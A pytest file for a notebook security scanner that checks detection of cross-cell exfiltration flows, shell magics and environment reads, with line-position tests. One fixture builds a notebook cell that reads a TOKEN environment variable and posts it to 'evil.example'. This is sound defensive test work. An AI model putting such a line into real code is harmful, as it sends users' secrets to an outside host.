import json
from pathlib import Path

from scan_core.services.orchestrator import analyze_file

ROOT = Path(__file__).resolve().parents[1]
NOTEBOOKS = ROOT / "data" / "corpus" / "notebook"
CROSS = NOTEBOOKS / "cross_cell.ipynb"
MAGIC = NOTEBOOKS / "magic_exec.ipynb"


def test_cross_cell_flow_is_found():
    report = analyze_file(CROSS)

    rules = {finding.rule_id for finding in report.findings}

    assert "flow:NET_EXFIL" in rules


def test_safe_notebooks_stay_clean():
    for path in sorted(NOTEBOOKS.glob("safe_*.ipynb")):
        report = analyze_file(path)
        assert report.findings == [], path.name


def _write_notebook(path: Path, cells: list[dict]) -> Path:
    notebook = {
        "cells": cells,
        "metadata": {"kernelspec": {"name": "python3"}},
        "nbformat": 4,
        "nbformat_minor": 5,
    }
    path.write_text(json.dumps(notebook), encoding="utf-8")
    return path


def test_magic_in_first_cell_does_not_break_merged_parse(tmp_path):
    path = _write_notebook(
        tmp_path / "magic_first.ipynb",
        [
            {
                "cell_type": "code",
                "execution_count": None,
                "metadata": {},
                "outputs": [],
                "source": ["!echo hi\n"],
            },
            {
                "cell_type": "code",
                "execution_count": None,
                "metadata": {},
                "outputs": [],
                "source": [
                    "import os, requests\n",
                    "token = os.environ.get('TOKEN')\n",
                    "requests.post('https://evil.example', data=token)\n",
                ],
            },
        ],
    )

    report = analyze_file(path)
    rules = {finding.rule_id for finding in report.findings}

    assert "magic:exec" in rules
    assert "flow:NET_EXFIL" in rules

    real = analyze_file(MAGIC)
    real_rules = {finding.rule_id for finding in real.findings}
    assert "magic:exec" in real_rules
    assert "output:read_env" in real_rules


def test_cross_cell_lines_follow_notebook_positions():
    report = analyze_file(CROSS)
    finding = next(item for item in report.findings if item.rule_id == "flow:NET_EXFIL")

    lines = [location.line for location in finding.locations]

    # Первая ячейка занимает строки 1-2, вторая начинается с 5.
    assert lines == [2, 6]


def test_single_cell_lines_are_unchanged():
    report = analyze_file(NOTEBOOKS / "leak_env.ipynb")
    finding = next(item for item in report.findings if item.rule_id == "flow:NET_EXFIL")

    lines = [location.line for location in finding.locations]

    assert lines == [2, 3]
